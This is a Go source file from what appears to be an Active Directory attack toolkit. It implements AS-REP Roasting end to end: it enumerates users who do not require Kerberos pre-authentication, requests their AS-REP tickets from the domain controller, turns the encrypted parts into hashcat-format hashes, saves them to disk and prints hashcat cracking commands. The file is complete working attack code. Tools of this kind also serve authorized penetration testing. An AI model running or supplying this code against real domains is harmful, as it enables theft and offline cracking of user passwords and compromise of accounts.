package kerberos

import (
	"encoding/binary"
	"encoding/hex"
	"fmt"
	"net"
	"strings"
	"time"

	"github.com/jcmturner/gokrb5/v8/client"
	"github.com/jcmturner/gokrb5/v8/config"
	"github.com/jcmturner/gokrb5/v8/iana/etypeID"
	"github.com/jcmturner/gokrb5/v8/messages"
	"github.com/jcmturner/gokrb5/v8/types"
	"github.com/stingrai-io/stingad/internal/auth"
	"github.com/stingrai-io/stingad/internal/output"
	"github.com/stingrai-io/stingad/pkg/models"
)

// ASREPRoast performs the AS-REP Roasting attack
// Targets users with DONT_REQ_PREAUTH flag set
func ASREPRoast() error {
	output.PrintHeader("AS-REP Roasting Attack")
	output.PrintInfo("Searching for users with DONT_REQ_PREAUTH...")

	ctx := auth.GetContext()
	if ctx == nil {
		return fmt.Errorf("authentication context not initialized")
	}

	// Get users with DONT_REQ_PREAUTH flag
	// userAccountControl:1.2.840.113556.1.4.803:=4194304
	// This is LDAP extensible match for bitwise AND
	filter := "(&(objectClass=user)(objectCategory=person)(userAccountControl:1.2.840.113556.1.4.803:=4194304))"
	attributes := []string{
		"sAMAccountName",
		"distinguishedName",
		"userAccountControl",
	}

	result, err := ctx.Search(filter, attributes, "")
	if err != nil {
		return fmt.Errorf("failed to enumerate users: %w", err)
	}

	if len(result.Entries) == 0 {
		output.PrintWarning("No users with DONT_REQ_PREAUTH found")
		return nil
	}

	output.PrintSuccess("Found %d user(s) with DONT_REQ_PREAUTH", len(result.Entries))

	// Request AS-REP for each user
	var tickets []models.KerberosTicket

	for _, entry := range result.Entries {
		username := entry.GetAttributeValue("sAMAccountName")
		dn := entry.GetAttributeValue("distinguishedName")

		output.PrintInfo("User: %s", username)
		output.PrintVerbose("DN: %s", dn)

		ticket, err := requestASREP(ctx, username)
		if err != nil {
			output.PrintError("Failed to request AS-REP for %s: %v", username, err)
			continue
		}

		if ticket != nil {
			tickets = append(tickets, *ticket)
		}

		fmt.Println()
	}

	if len(tickets) == 0 {
		output.PrintWarning("No AS-REP hashes were extracted")
		return nil
	}

	// Display results
	output.PrintHeader("AS-REP Hashes (Hashcat Format)")

	hashes := make([]string, 0, len(tickets))
	for _, ticket := range tickets {
		fmt.Println(ticket.Hash)
		hashes = append(hashes, ticket.Hash)
	}

	// Save to file
	filename := fmt.Sprintf("asreproast_%s.txt", time.Now().Format("20060102_150405"))
	if err := output.SaveToFile(filename, hashes); err != nil {
		output.PrintError("Failed to save hashes: %v", err)
	}

	// Show cracking instructions
	showASREPHashcatCommands()

	return nil
}

// requestASREP requests an AS-REP for a user without pre-authentication
func requestASREP(ctx *auth.Context, username string) (*models.KerberosTicket, error) {
	// Create Kerberos client configuration
	krb5conf := config.New()
	krb5conf.LibDefaults.DefaultRealm = strings.ToUpper(ctx.Domain)
	krb5conf.Realms = []config.Realm{
		{
			Realm: strings.ToUpper(ctx.Domain),
			KDC:   []string{ctx.DomainController + ":88"},
		},
	}

	// Create client without password to request AS-REP
	cl := client.NewWithPassword(
		username,
		strings.ToUpper(ctx.Domain),
		"", // No password - triggers AS-REP roasting
		krb5conf,
		client.DisablePAFXFAST(true),
		client.AssumePreAuthentication(false),
	)

	// Build AS-REQ without pre-authentication
	asReq, err := messages.NewASReqForTGT(cl.Credentials.Domain(), cl.Config, cl.Credentials.CName())
	if err != nil {
		return nil, fmt.Errorf("failed to create AS-REQ: %w", err)
	}

	// Remove all PA-DATA (pre-authentication data)
	asReq.PAData = types.PADataSequence{}

	// Marshal and send to KDC
	b, err := asReq.Marshal()
	if err != nil {
		return nil, fmt.Errorf("failed to marshal AS-REQ: %w", err)
	}

	// Send directly to KDC using UDP
	output.PrintVerbose("Sending AS-REQ without pre-auth to KDC...")
	rb, err := sendToKDC(b, ctx.DomainController+":88")
	if err != nil {
		return nil, fmt.Errorf("failed to send to KDC: %w", err)
	}

	if len(rb) == 0 {
		return nil, fmt.Errorf("no response from KDC")
	}

	// Try to parse as AS-REP first (user doesn't require pre-auth)
	var asRep messages.ASRep
	err = asRep.Unmarshal(rb)
	if err == nil {
		// Successfully got AS-REP - extract hash
		output.PrintSuccess("Received AS-REP for: %s", username)
		return extractASREPHash(asRep, username, ctx)
	}

	// If not AS-REP, might be KRB-ERROR
	var krberr messages.KRBError
	err = krberr.Unmarshal(rb)
	if err == nil {
		// Got KRB-ERROR - check error code
		if krberr.ErrorCode == 25 { // KDC_ERR_PREAUTH_REQUIRED
			return nil, fmt.Errorf("user requires pre-authentication (not vulnerable)")
		}
		return nil, fmt.Errorf("KRB-ERROR code: %d - %s", krberr.ErrorCode, krberr.EText)
	}

	return nil, fmt.Errorf("failed to parse KDC response")
}

// extractASREPHash extracts the hash in Hashcat format from an AS-REP message
func extractASREPHash(asrep messages.ASRep, username string, ctx *auth.Context) (*models.KerberosTicket, error) {
	// Get encryption type
	etype := asrep.EncPart.EType

	// Get encrypted data
	encData := hex.EncodeToString(asrep.EncPart.Cipher)

	// Determine Hashcat mode
	var hashcatMode int
	var encType string

	switch etype {
	case etypeID.RC4_HMAC:
		hashcatMode = 18200
		encType = "RC4-HMAC"
	case etypeID.AES128_CTS_HMAC_SHA1_96:
		hashcatMode = 19600
		encType = "AES128"
	case etypeID.AES256_CTS_HMAC_SHA1_96:
		hashcatMode = 19700
		encType = "AES256"
	default:
		return nil, fmt.Errorf("unsupported encryption type: %d", etype)
	}

	// Build Hashcat format
	// Format: $krb5asrep$<etype>$<username>@<realm>$<encrypted_data>
	// Note: The encrypted_data is the entire EncPart.Cipher as one hex string
	// Reference: https://hashcat.net/wiki/doku.php?id=example_hashes
	realm := strings.ToUpper(asrep.CRealm)

	var hash string
	if etype == etypeID.RC4_HMAC {
		// RC4 format (mode 18200): $krb5asrep$23$user@REALM$hexdata
		// Where hexdata is the ENTIRE cipher, not split into checksum+encrypted
		hash = fmt.Sprintf("$krb5asrep$23$%s@%s$%s",
			username, realm, encData)
	} else if etype == etypeID.AES128_CTS_HMAC_SHA1_96 {
		// AES128 format (mode 19600)
		hash = fmt.Sprintf("$krb5asrep$17$%s@%s$%s",
			username, realm, encData)
	} else if etype == etypeID.AES256_CTS_HMAC_SHA1_96 {
		// AES256 format (mode 19700)
		hash = fmt.Sprintf("$krb5asrep$18$%s@%s$%s",
			username, realm, encData)
	} else {
		// Fallback for other encryption types
		hash = fmt.Sprintf("$krb5asrep$%d$%s@%s$%s",
			etype, username, realm, encData)
	}

	ticket := &models.KerberosTicket{
		Username:       username,
		Hash:           hash,
		EncryptionType: encType,
		HashcatMode:    hashcatMode,
	}

	return ticket, nil
}

// sendToKDC sends a Kerberos message to the KDC and returns the response
func sendToKDC(message []byte, kdcAddress string) ([]byte, error) {
	// Try TCP first (more reliable for larger messages)
	conn, err := net.DialTimeout("tcp", kdcAddress, 5*time.Second)
	if err != nil {
		// Fallback to UDP
		conn, err = net.DialTimeout("udp", kdcAddress, 5*time.Second)
		if err != nil {
			return nil, fmt.Errorf("failed to connect to KDC: %w", err)
		}
	}
	defer conn.Close()

	// Set read/write timeouts
	conn.SetDeadline(time.Now().Add(10 * time.Second))

	// For TCP, prepend message length (4 bytes, big-endian)
	if _, ok := conn.(*net.TCPConn); ok {
		length := make([]byte, 4)
		binary.BigEndian.PutUint32(length, uint32(len(message)))
		if _, err := conn.Write(length); err != nil {
			return nil, fmt.Errorf("failed to write length: %w", err)
		}
	}

	// Write message
	if _, err := conn.Write(message); err != nil {
		return nil, fmt.Errorf("failed to write message: %w", err)
	}

	// Read response
	response := make([]byte, 8192)
	n, err := conn.Read(response)
	if err != nil {
		return nil, fmt.Errorf("failed to read response: %w", err)
	}

	// For TCP, skip the length prefix (first 4 bytes)
	if _, ok := conn.(*net.TCPConn); ok {
		if n > 4 {
			return response[4:n], nil
		}
		return nil, fmt.Errorf("response too short")
	}

	return response[:n], nil
}

// showASREPHashcatCommands displays AS-REP cracking instructions
func showASREPHashcatCommands() {
	output.PrintHeader("Hashcat Cracking Instructions")

	output.PrintInfo("AS-REP hashes (mode 18200):")
	fmt.Println("  hashcat -m 18200 asreproast_*.txt wordlist.txt")
	fmt.Println()

	output.PrintInfo("With optimizations:")
	fmt.Println("  hashcat -m 18200 -O -w 3 asreproast_*.txt wordlist.txt")
	fmt.Println()

	output.PrintWarning("Tip: AS-REP roasting works against users who don't require Kerberos pre-authentication")
}
